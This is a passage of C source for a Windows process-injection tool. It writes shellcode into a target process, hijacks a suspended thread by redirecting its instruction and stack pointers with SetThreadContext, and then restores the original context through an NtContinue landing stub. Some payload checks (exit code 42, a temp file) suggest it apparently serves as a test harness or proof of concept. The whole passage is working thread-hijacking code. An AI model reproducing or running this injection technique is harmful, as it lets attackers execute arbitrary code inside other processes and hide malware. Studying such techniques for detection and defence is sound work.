    printf("[+] VirtualAllocEx shellcode: 0x%p (%lu bytes, %s)\n", remote_sc,
           (unsigned long)sc_size, use_rwx ? "RWX" : "RW");

    if (!WriteProcessMemory(h_proc, remote_sc, sc, sc_size, &written) ||
        written != sc_size) {
        fprintf(stderr, "[-] WriteProcessMemory(shellcode) failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)sc_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory shellcode: %lu/%lu bytes\n",
           (unsigned long)written, (unsigned long)sc_size);

    if (!use_rwx) {
        if (!VirtualProtectEx(h_proc, remote_sc, sc_size,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(shellcode) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] VirtualProtectEx shellcode: RW -> RX\n");
    }

    remote_ctx = VirtualAllocEx(h_proc, NULL, sizeof(CONTEXT) + 0x40,
                                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_ctx) {
        fprintf(stderr, "[-] VirtualAllocEx(context) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    remote_marker = (LPVOID)((BYTE *)remote_ctx + ((sizeof(CONTEXT) + 15) & ~(size_t)15));
    remote_marker2 = (LPVOID)((BYTE *)remote_marker + sizeof(DWORD));
    printf("[+] VirtualAllocEx context: 0x%p (saved CONTEXT), marker=0x%p, marker2=0x%p\n",
           remote_ctx, remote_marker, remote_marker2);

    {
        DWORD zero_markers[2] = { 0, 0 };
        if (!WriteProcessMemory(h_proc, remote_marker, zero_markers,
                                sizeof(zero_markers), &written) ||
            written != sizeof(zero_markers)) {
            fprintf(stderr, "[-] WriteProcessMemory(markers) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
    }

    remote_stack = VirtualAllocEx(h_proc, NULL, REMOTE_STACK_SIZE,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_stack) {
        fprintf(stderr, "[-] VirtualAllocEx(stack) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] VirtualAllocEx stack: 0x%p (%lu bytes)\n", remote_stack,
           (unsigned long)REMOTE_STACK_SIZE);

    remote_stub = VirtualAllocEx(h_proc, NULL, 0x1000,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_stub) {
        fprintf(stderr, "[-] VirtualAllocEx(stub) failed (error %lu)\n", GetLastError());
        goto cleanup;
    }

    {
        BYTE stub_code[128];
        size_t stub_len = build_restore_stub(stub_code,
                                             (ULONG_PTR)remote_marker,
                                             (ULONG_PTR)remote_ctx,
                                             remote_ntcontinue);
        if (!WriteProcessMemory(h_proc, remote_stub, stub_code, stub_len, &written) ||
            written != stub_len) {
            fprintf(stderr, "[-] WriteProcessMemory(stub) failed (error %lu, wrote %lu/%lu)\n",
                    GetLastError(), (unsigned long)written, (unsigned long)stub_len);
            goto cleanup;
        }
        printf("[+] remote restore stub: 0x%p (%lu bytes) -> NtContinue(0x%p)\n",
               remote_stub, (unsigned long)stub_len,
               (void *)(ULONG_PTR)remote_ntcontinue);
    }

    /* 4. Suspend target thread and capture the original context. */
    prev_suspend = SuspendThread(h_thread);
    if (prev_suspend == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    printf("[+] SuspendThread: tid=%lu previous suspend count=%lu\n",
           (unsigned long)target_thread_id, (unsigned long)prev_suspend);
    if (prev_suspend != 0) {
        fprintf(stderr, "[-] target thread was already suspended (count=%lu); refusing to hijack\n",
                (unsigned long)prev_suspend);
        ResumeThread(h_thread); /* undo our increment */
        safe_to_free = 1;
        goto cleanup;
    }
    suspended = 1;

    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    orig_ctx.ContextFlags = CONTEXT_ALL;
    if (!GetThreadContext(h_thread, &orig_ctx)) {
        DWORD err = GetLastError();
        ZeroMemory(&orig_ctx, sizeof(orig_ctx));
        orig_ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(h_thread, &orig_ctx)) {
            fprintf(stderr, "[-] GetThreadContext(tid=%lu) failed (error %lu, fallback error %lu)\n",
                    (unsigned long)target_thread_id, (unsigned long)err, GetLastError());
            goto cleanup;
        }
        printf("[*] GetThreadContext(CONTEXT_ALL) failed (error %lu); captured CONTEXT_FULL\n",
               (unsigned long)err);
    } else {
        printf("[+] GetThreadContext: CONTEXT_ALL captured\n");
    }
    orig_valid = 1;
    printf("[+] original context: RIP=0x%p RSP=0x%p EFLAGS=0x%lx\n",
           (void *)(ULONG_PTR)orig_ctx.Rip, (void *)(ULONG_PTR)orig_ctx.Rsp,
           (unsigned long)orig_ctx.EFlags);

    /* Save a copy of the original context remotely whose RIP enters a landing
     * stub after NtContinue restores all original registers/flags. The landing
     * stub records RESTORED_MARKER and jumps to the original RIP, so the
     * injector can free the restore-stub allocations without racing a thread
     * still preempted inside NtContinue. */
    {
        CONTEXT restore_ctx = orig_ctx;
        ULONG_PTR landing_addr = (ULONG_PTR)remote_stub + LANDING_STUB_OFFSET;
        BYTE landing_code[64];
        size_t landing_len;

        restore_ctx.Rip = (DWORD64)landing_addr;
        landing_len = build_landing_stub(landing_code, landing_addr,
                                         (ULONG_PTR)remote_marker2,
                                         (ULONGLONG)orig_ctx.Rip);
        if (!WriteProcessMemory(h_proc, (LPVOID)landing_addr, landing_code,
                                landing_len, &written) || written != landing_len) {
            fprintf(stderr, "[-] WriteProcessMemory(landing stub) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        if (!WriteProcessMemory(h_proc, remote_ctx, &restore_ctx, sizeof(restore_ctx),
                                &written) || written != sizeof(restore_ctx)) {
            fprintf(stderr, "[-] WriteProcessMemory(original CONTEXT) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        if (!VirtualProtectEx(h_proc, remote_stub, 0x1000,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(stub) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] wrote restore CONTEXT to 0x%p (RIP -> landing stub 0x%p) and landing stub "
               "(%lu bytes, RW -> RX) targeting original RIP 0x%p\n",
               remote_ctx, (void *)landing_addr, (unsigned long)landing_len,
               (void *)(ULONG_PTR)orig_ctx.Rip);
    }

    /* Build the crafted remote stack: shellcode entry RSP must be 16-byte
     * aligned minus 8 (normal x64 function-entry alignment after a call), with
     * the restore stub as the return address. */
    {
        ULONGLONG stack_base = (ULONGLONG)(ULONG_PTR)remote_stack;
        ULONGLONG stack_end  = (stack_base + REMOTE_STACK_SIZE) & ~(ULONGLONG)0xF;
        ULONGLONG new_rsp    = stack_end - 8;
        ULONGLONG ret_addr   = (ULONGLONG)(ULONG_PTR)remote_stub;

        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)new_rsp,
                                &ret_addr, sizeof(ret_addr), &written) ||
            written != sizeof(ret_addr)) {
            fprintf(stderr, "[-] WriteProcessMemory(return stub on remote stack) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] remote stack: RSP=0x%p [RSP]=restore stub 0x%p\n",
               (void *)(ULONG_PTR)new_rsp, remote_stub);

        hijack_ctx = orig_ctx;
        hijack_ctx.Rip = (DWORD64)(ULONG_PTR)remote_sc;
        hijack_ctx.Rsp = (DWORD64)new_rsp;

        /* 5. Redirect RIP/RSP, resume, and let the thread run the payload. */
        if (!SetThreadContext(h_thread, &hijack_ctx)) {
            fprintf(stderr, "[-] SetThreadContext(tid=%lu) failed (error %lu)\n",
                    (unsigned long)target_thread_id, GetLastError());
            goto cleanup;
        }
        context_hijacked = 1;
        printf("[+] SetThreadContext: RIP 0x%p -> 0x%p, RSP 0x%p -> 0x%p\n",
               (void *)(ULONG_PTR)orig_ctx.Rip, remote_sc,
               (void *)(ULONG_PTR)orig_ctx.Rsp, (void *)(ULONG_PTR)new_rsp);
    }

    prev_resume = ResumeThread(h_thread);
    if (prev_resume == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    resumed = 1;
    printf("[+] ResumeThread: tid=%lu previous suspend count=%lu\n",
           (unsigned long)target_thread_id, (unsigned long)prev_resume);

    /* 6. Wait for shellcode completion / restore stub or process exit. */
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr, "[-] target did not execute exit_error payload within %lu ms "
                    "(precondition may be missing: target thread may be unsuitable/blocked)\n",
                    (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by hijacked thread payload with exit code 42\n");
    } else {
        int exited_during_wait = 0;
        if (!wait_for_marker(h_proc, remote_marker, COMPLETION_MARKER, timeout_ms,
                             &exited_during_wait)) {
            if (exited_during_wait) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited before shellcode completion marker "
                        "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] shellcode did not complete within %lu ms "
                        "(precondition may be missing or target thread could not run the payload; "
                        "try --thread-id TID for a known idle/waiting thread)\n",
                        (unsigned long)timeout_ms);
            }
            goto cleanup;
        }
        printf("[+] restore stub ran: completion marker 0x%08lx written; waiting for "
               "NtContinue landing restore marker\n", (unsigned long)COMPLETION_MARKER);

        exited_during_wait = 0;
        if (!wait_for_marker(h_proc, remote_marker2, RESTORED_MARKER, timeout_ms,
                             &exited_during_wait)) {
            if (exited_during_wait) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited before restore marker "
                        "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] NtContinue landing restore marker not observed within "
                        "%lu ms; leaving remote allocations in place\n",
                        (unsigned long)timeout_ms);
            }
            goto cleanup;
        }
        printf("[+] landing stub ran: restore marker 0x%08lx written; original context restored\n",
               (unsigned long)RESTORED_MARKER);
        free_payload = 1;

        /* Landing stub is a few bytes past NtContinue; brief settle only. */
        Sleep(RESTORE_SETTLE_MS);

        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited during restore settle, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running; original context restored\n");
        }
        if (process_exited && result_check && strcmp(result_check, "exit_error") != 0) {
            fprintf(stderr, "[-] target exited unexpectedly after restore during %s "
                    "(exit code=%lu)\n", result_check, (unsigned long)process_code);
            goto cleanup;
        }

        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            char path_ascii[MAX_PATH + 128];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                wide_to_narrow(path, path_ascii, sizeof(path_ascii));
                printf("[+] verified temp file created: %s\n", path_ascii);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            if (spawned) {
                printf("[+] print_message executed (output appears on inherited stdout)\n");
            } else {
                printf("[*] print_message executed on existing --pid target; delivery is not "
                       "remotely verifiable (use create_temp_file to verify)\n");
            }
        } else {
            printf("[+] shellcode executed and returned via restore stub\n");
        }
    }

    rc = 0;

cleanup:
    /* If the thread is still suspended, undo our hijack before resuming it. */
    if (h_thread && suspended && !resumed) {
        if (context_hijacked && orig_valid) {
            if (SetThreadContext(h_thread, &orig_ctx)) {
                printf("[*] restored original thread context before resume\n");
            } else {
                fprintf(stderr, "[-] failed to restore original thread context (error %lu)\n",
                        GetLastError());
            }
        }
        if (ResumeThread(h_thread) != (DWORD)-1) {
            printf("[*] resumed suspended thread after aborting hijack\n");
            safe_to_free = 1;
        } else {
            fprintf(stderr, "[-] ResumeThread during cleanup failed (error %lu)\n", GetLastError());
        }
    }

    if (h_proc && !process_exited) {
        if (safe_to_free || free_payload) {
            if (remote_sc) {
                VirtualFreeEx(h_proc, remote_sc, 0, MEM_RELEASE);
            }
            if (remote_ctx) {
                VirtualFreeEx(h_proc, remote_ctx, 0, MEM_RELEASE);
            }
            if (remote_stack) {
                VirtualFreeEx(h_proc, remote_stack, 0, MEM_RELEASE);
            }
            remote_sc = NULL;
            remote_ctx = NULL;
            remote_stack = NULL;
        }
        if (safe_to_free) {
            if (remote_stub) {
                VirtualFreeEx(h_proc, remote_stub, 0, MEM_RELEASE);
                remote_stub = NULL;
            }
            printf("[+] cleanup: remote allocations freed\n");
        } else if (free_payload) {
            printf("[*] cleanup: leaving landing/restore stub page 0x%p in target "
                   "(may still hold the landing jump)\n", remote_stub);
        } else if (remote_sc || remote_ctx || remote_stack || remote_stub) {
            printf("[*] cleanup: leaving remote allocations in target "
                   "(hijacked thread may still reference them)\n");
        }
    }
    free_thread_set(&threads);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running with original "
               "thread context restored\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
